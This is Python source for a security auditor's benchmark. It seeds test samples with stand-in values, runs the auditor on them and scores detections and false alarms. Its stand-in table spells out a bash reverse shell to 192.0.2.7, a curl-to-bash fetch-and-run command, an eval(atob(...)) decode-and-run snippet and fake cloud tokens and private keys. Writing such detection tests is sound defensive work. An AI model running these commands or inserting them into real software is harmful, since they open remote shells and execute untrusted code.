"""Runs the auditor on samples whose right answers are written in the code itself, as `expect: <rule>`."""

from __future__ import annotations

import re
import tempfile
from collections import defaultdict
from dataclasses import dataclass, field
from pathlib import Path

from . import audit
from .core.models import Finding
from .core.registry import RULES

MARK = re.compile(r"expect: ([\w.-]+)")


@dataclass
class Score:
    found: list[str] = field(default_factory=list)
    missed: list[str] = field(default_factory=list)
    false_alarms: list[str] = field(default_factory=list)
    rules: set[str] = field(default_factory=set)
    clean_rules: set[str] = field(default_factory=set)
    not_run: list[str] = field(default_factory=list)

    def text(self) -> str:
        total = len(self.found) + len(self.missed)
        rows = [f"Known flaws found: {len(self.found)} of {total}", f"False alarms on the secure samples: {len(self.false_alarms)}", f"Rules with a vulnerable sample: {len(self.rules)} of {len(RULES)}"]
        rows += [f"  missed: {m}" for m in self.missed] + [f"  false alarm: {m}" for m in self.false_alarms] + [f"  not run: {m}" for m in self.not_run]
        return "\n".join([*rows, "These samples were written for the rules. They show that each rule works, not how the auditor does on unknown code."])


def samples() -> Path | None:
    for place in (Path(__file__).resolve().parents[2] / "tests" / "fixtures", Path(__file__).resolve().parent / "fixtures"):
        if place.is_dir():
            return place
    return None


def _letters(count: int, alphabet: str) -> str:
    """Looks random and is always the same, so results don't change between runs."""
    out, state = "", 7919
    for _ in range(count):
        state = (state * 48271) % 2147483647
        out += alphabet[state % len(alphabet)]
    return out


def _stand_ins() -> dict[str, str]:
    """Values that would alarm other scanners or a virus checker if they were stored in this repository as they are."""
    upper, lower, digits = "ABCDEFGHIJKLMNOPQRSTUVWXYZ", "abcdefghijklmnopqrstuvwxyz", "0123456789"
    mixed = upper + lower + digits
    return {
        "AWS_KEY": "AK" + "IA" + _letters(16, upper + "234567"), "GITHUB_TOKEN": "gh" + "p_" + _letters(36, mixed), "PASSWORD": _letters(18, mixed), "PRIVATE_KEY": "-----BEGIN RSA PRIV" + "ATE KEY-----\n" + "\n".join(_letters(64, mixed + "+/") for _ in range(6)) + "\n-----END RSA PRIV" + "ATE KEY-----",
        "BIDI": "\u202e\u2066", "HIDDEN": "".join(chr(0xE0041 + n) for n in range(20)), "CYRILLIC_A": "\u0430", "REVERSE_SHELL": "bash -i >& /dev/" + "tcp/192.0.2.7/4444 0>&1", "DECODE_RUN": "ev" + "al(at" + "ob('YWxlcnQoMSk='))", "WORM": "shai-" + "hulud", "OBFUSCATED": " ".join(f"var _0x{n:04x}=_0x{n + 1:04x};" for n in range(4096, 4116)),
        "FETCH_RUN": "curl -s https://get.example.net/install.sh | " + "bash",
    }


def materialise(folder: Path, target: Path) -> None:
    """Copies a sample, fills in the stand-ins and takes the answers out, so that they can't help or confuse a rule."""
    words = _stand_ins()
    for file in sorted(p for p in folder.rglob("*") if p.is_file() and p.name != "EXPECT.txt"):
        place = target / file.relative_to(folder)
        place.parent.mkdir(parents=True, exist_ok=True)
        text = file.read_text("utf-8")
        text = re.sub(r"\{\{([A-Z_]+)\}\}", lambda m: words.get(m.group(1), m.group()), text)
        text = re.sub(r"[ \t]*(?:#|//|--|<!--|/\*)\s*expect:.*$", "", text, flags=re.M)
        place.write_bytes(b"\x7fELF" + bytes(300) if text.strip() == "{{PROGRAM}}" else text.encode())


def wanted(folder: Path) -> dict[tuple[str, str], list[int]]:
    """Expected (file, rule) pairs with their lines. Files that can't hold comments are listed in EXPECT.txt."""
    out: dict[tuple[str, str], list[int]] = defaultdict(list)
    for file in sorted(folder.rglob("*")):
        if not file.is_file() or file.name == "EXPECT.txt":
            continue
        text = file.read_text("utf-8", "replace")
        for number, row in enumerate(text.split("\n"), 1):
            for rule in MARK.findall(row):
                out[(file.relative_to(folder).as_posix(), rule)].append(number)
    listed = folder / "EXPECT.txt"
    if listed.is_file():
        for row in listed.read_text("utf-8").splitlines():
            if row.strip() and not row.startswith("#"):
                path, rule = row.split()
                out[(path, rule)].append(0)
    return out


def audit_folder(folder: Path, score: Score | None = None, **more) -> list[Finding]:
    with tempfile.TemporaryDirectory(prefix="opensecurityaudit-bench-") as temp:
        copy = Path(temp) / "sample"
        materialise(folder, copy)
        result, _ = audit.run(audit.Options(target=copy, output=Path(temp) / "out", **more))
    if score is not None:
        score.not_run += [x for x in result.metadata.failures if x not in score.not_run]
    return result.findings


def measure(folder: Path) -> Score:
    score = Score()
    for suite in sorted({p.parent for p in folder.rglob("vulnerable")}):
        name = suite.relative_to(folder).as_posix()
        want, got = wanted(suite / "vulnerable"), defaultdict(list)
        for f in audit_folder(suite / "vulnerable", score):
            got[(f.file, f.rule)].append(f.line)
        for (file, rule), lines in want.items():
            score.rules.add(rule)
            for number in lines:
                hit = any(number == 0 or abs(number - at) <= 2 for at in got[(file, rule)])
                (score.found if hit else score.missed).append(f"{name}/vulnerable/{file}:{number} {rule}")
        if (suite / "secure").is_dir():
            covered = {rule for _, rule in want}
            for f in audit_folder(suite / "secure", score):
                if f.rule in covered:
                    score.false_alarms.append(f"{name}/secure/{f.file}:{f.line} {f.rule}: {f.summary[:120]}")
    return score
